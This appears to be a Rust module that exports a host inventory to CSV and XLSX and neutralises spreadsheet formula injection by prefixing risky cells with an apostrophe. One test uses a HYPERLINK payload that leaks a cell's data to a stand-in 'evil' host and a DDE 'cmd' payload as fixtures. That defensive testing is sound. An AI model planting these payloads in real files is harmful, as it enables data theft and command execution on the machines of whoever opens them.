//! Hosts → CSV export. The column set mirrors the bulk-import format
//! (D-025) so an exported file round-trips through "Import hosts…" as-is.
//! Credentials are never exported (same rule as import, D-025).

use std::path::Path;

use crate::db::hosts::Host;
use crate::error::{AppError, AppResult};

pub const EXPORT_HEADERS: [&str; 8] = [
    "label",
    "hostname",
    "port",
    "username",
    "color",
    "tag",
    "linux_flavor",
    "notes",
];

/// Writes all hosts to an `.xlsx` workbook with the same column set as the
/// CSV export (D-058), so it round-trips through "Import hosts…" as well.
pub fn write_hosts_xlsx(hosts: &[Host], path: &Path) -> AppResult<()> {
    use rust_xlsxwriter::{Format, Workbook};

    let mut workbook = Workbook::new();
    let sheet = workbook.add_worksheet();
    sheet
        .set_name("Hosts")
        .map_err(|e| AppError::State(format!("xlsx sheet name: {e}")))?;

    let header = Format::new().set_bold();
    for (col, title) in EXPORT_HEADERS.iter().enumerate() {
        sheet
            .write_string_with_format(0, col as u16, *title, &header)
            .map_err(|e| AppError::State(format!("xlsx write: {e}")))?;
    }
    for (i, h) in hosts.iter().enumerate() {
        let row = (i + 1) as u32;
        // port is written as text to match the CSV/import contract (the
        // importer normalizes numeric cells anyway, but keeping every column
        // textual avoids Excel reformatting surprises).
        let cells = [
            h.label.as_str(),
            h.hostname.as_str(),
            &h.port.to_string(),
            h.username.as_str(),
            h.color.as_str(),
            h.tag.as_deref().unwrap_or(""),
            h.linux_flavor.as_deref().unwrap_or(""),
            h.notes.as_deref().unwrap_or(""),
        ];
        for (col, value) in cells.iter().enumerate() {
            sheet
                .write_string(row, col as u16, *value)
                .map_err(|e| AppError::State(format!("xlsx write: {e}")))?;
        }
    }
    workbook
        .save(path)
        .map_err(|e| AppError::State(format!("could not create xlsx: {e}")))?;
    Ok(())
}

/// The first characters that make a spreadsheet read a CSV cell as a
/// formula: `=`, `+`, `-` and `@`, plus a tab or carriage return in front of
/// one. A host's notes or label from an imported file could start with one,
/// and `=HYPERLINK(...)` or a DDE call would run when the export is opened.
const FORMULA_STARTS: &[char] = &['=', '+', '-', '@', '\t', '\r'];

/// Whether a cell, after any leading apostrophes, starts like a formula. The
/// export puts one more apostrophe in front of such a cell, and the import
/// ([`crate::import`]) takes one off, so every value round-trips: a value that
/// really started `'=` is written `''=` and read back as `'=`.
pub fn starts_like_formula(cell: &str) -> bool {
    cell.trim_start_matches('\'').starts_with(FORMULA_STARTS)
}

/// A cell as the CSV writes it: inert in a spreadsheet. See
/// [`starts_like_formula`].
fn csv_cell(value: &str) -> std::borrow::Cow<'_, str> {
    if starts_like_formula(value) {
        format!("'{value}").into()
    } else {
        value.into()
    }
}

pub fn write_hosts_csv(hosts: &[Host], path: &Path) -> AppResult<()> {
    let mut wtr = csv::Writer::from_path(path)
        .map_err(|e| AppError::State(format!("could not create CSV: {e}")))?;
    wtr.write_record(EXPORT_HEADERS)
        .map_err(|e| AppError::State(format!("CSV write: {e}")))?;
    for h in hosts {
        let port = h.port.to_string();
        let cells = [
            h.label.as_str(),
            h.hostname.as_str(),
            port.as_str(),
            h.username.as_str(),
            h.color.as_str(),
            h.tag.as_deref().unwrap_or(""),
            h.linux_flavor.as_deref().unwrap_or(""),
            h.notes.as_deref().unwrap_or(""),
        ];
        wtr.write_record(cells.iter().map(|c| csv_cell(c).into_owned()))
            .map_err(|e| AppError::State(format!("CSV write: {e}")))?;
    }
    wtr.flush()?;
    Ok(())
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::db::hosts::{self, HostInput};
    use crate::db::open_in_memory;

    fn input(label: &str, notes: Option<&str>) -> HostInput {
        HostInput {
            label: label.into(),
            hostname: "10.0.0.1".into(),
            port: 22,
            username: "ops".into(),
            color: "#3b82f6".into(),
            tag: None,
            linux_flavor: Some("ubuntu".into()),
            notes: notes.map(Into::into),
        }
    }

    #[test]
    fn export_writes_header_and_rows() {
        let conn = open_in_memory().unwrap();
        hosts::create(&conn, input("web-01", Some("primary"))).unwrap();
        hosts::create(&conn, input("web-02", None)).unwrap();
        let all = hosts::list_all(&conn).unwrap();

        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("hosts.csv");
        write_hosts_csv(&all, &path).unwrap();

        let text = std::fs::read_to_string(&path).unwrap();
        let mut lines = text.lines();
        assert_eq!(
            lines.next().unwrap(),
            "label,hostname,port,username,color,tag,linux_flavor,notes"
        );
        assert_eq!(
            lines.next().unwrap(),
            "web-01,10.0.0.1,22,ops,#3b82f6,,ubuntu,primary"
        );
        // Empty optionals export as empty cells, not literal "None".
        assert_eq!(lines.next().unwrap(), "web-02,10.0.0.1,22,ops,#3b82f6,,ubuntu,");
        assert_eq!(lines.next(), None);
    }

    #[test]
    fn export_quotes_fields_with_commas() {
        let conn = open_in_memory().unwrap();
        hosts::create(&conn, input("db-01", Some("rack 4, row 2"))).unwrap();
        let all = hosts::list_all(&conn).unwrap();

        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("hosts.csv");
        write_hosts_csv(&all, &path).unwrap();

        let text = std::fs::read_to_string(&path).unwrap();
        assert!(text.contains("\"rack 4, row 2\""));
    }

    #[test]
    fn xlsx_export_round_trips_through_import() {
        let conn = open_in_memory().unwrap();
        hosts::create(&conn, input("web-01", Some("primary"))).unwrap();
        hosts::create(&conn, input("db-01", None)).unwrap();
        let all = hosts::list_all(&conn).unwrap();

        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("hosts.xlsx");
        write_hosts_xlsx(&all, &path).unwrap();

        // The .xlsx parses and validates cleanly through the bulk-import path
        // (import::xlsx reader + same header mapping + validation as CSV).
        let raw = crate::import::parse_file(&path).unwrap();
        let previews =
            crate::import::validate_rows(&std::collections::HashSet::new(), raw);
        assert_eq!(previews.len(), 2);
        assert!(previews
            .iter()
            .all(|p| matches!(p.status, crate::import::RowStatus::Ready)));
        let web = previews
            .iter()
            .find(|p| p.label == "web-01")
            .expect("web-01 row present after xlsx round-trip");
        assert_eq!(web.notes.as_deref(), Some("primary"));
        assert!(previews.iter().any(|p| p.label == "db-01"));
    }

    /// The xlsx export writes every cell as text and adds no apostrophe, so
    /// the import takes none off: a note that starts `'=` keeps it.
    #[test]
    fn xlsx_keeps_a_leading_apostrophe() {
        let notes = ["'=already quoted", "=plain formula text", "''+two"];
        let conn = open_in_memory().unwrap();
        for (i, n) in notes.iter().enumerate() {
            hosts::create(&conn, input(&format!("h-{i}"), Some(n))).unwrap();
        }
        let all = hosts::list_all(&conn).unwrap();
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("hosts.xlsx");
        write_hosts_xlsx(&all, &path).unwrap();

        let raw = crate::import::parse_file(&path).unwrap();
        for (i, n) in notes.iter().enumerate() {
            let row = raw.iter().find(|r| r.label == format!("h-{i}")).unwrap();
            assert_eq!(row.notes, *n, "h-{i} did not round-trip");
        }
    }

    #[test]
    fn export_round_trips_through_import() {
        let conn = open_in_memory().unwrap();
        hosts::create(&conn, input("web-01", Some("primary"))).unwrap();
        let all = hosts::list_all(&conn).unwrap();

        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("hosts.csv");
        write_hosts_csv(&all, &path).unwrap();

        // An exported file parses and validates cleanly through the
        // bulk-import path (header mapping + same validation rules).
        let raw = crate::import::parse_file(&path).unwrap();
        let previews =
            crate::import::validate_rows(&std::collections::HashSet::new(), raw);
        assert_eq!(previews.len(), 1);
        assert!(matches!(previews[0].status, crate::import::RowStatus::Ready));
        assert_eq!(previews[0].label, "web-01");
        assert_eq!(previews[0].notes.as_deref(), Some("primary"));
    }

    /// A cell a spreadsheet would run as a formula is written with an
    /// apostrophe in front, and the import takes it off again, so the values
    /// come back exactly, a value that really started with an apostrophe
    /// included.
    #[test]
    fn formula_cells_are_inert_and_still_round_trip() {
        let notes = [
            "=HYPERLINK(\"http://evil/\"&A1,\"click\")",
            "+cmd|' /C calc'!A0",
            "-2+3",
            "@SUM(1,1)",
            "'=already quoted",
            "''+two",
            "plain, with a comma",
            "it's fine",
            "a=b",
        ];
        let conn = open_in_memory().unwrap();
        for (i, n) in notes.iter().enumerate() {
            hosts::create(&conn, input(&format!("h-{i}"), Some(n))).unwrap();
        }
        let all = hosts::list_all(&conn).unwrap();
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("hosts.csv");
        write_hosts_csv(&all, &path).unwrap();

        let mut rdr = csv::Reader::from_path(&path).unwrap();
        for rec in rdr.records() {
            let note = rec.unwrap()[7].to_string();
            let first = note.chars().next();
            assert!(
                !matches!(first, Some('=' | '+' | '-' | '@' | '\t' | '\r')),
                "{note} would run as a formula"
            );
        }

        let raw = crate::import::parse_file(&path).unwrap();
        for (i, n) in notes.iter().enumerate() {
            let row = raw.iter().find(|r| r.label == format!("h-{i}")).unwrap();
            assert_eq!(row.notes, *n, "h-{i} did not round-trip");
        }
        assert!(!starts_like_formula("it's"));
        assert!(starts_like_formula("''=x"));
    }
}
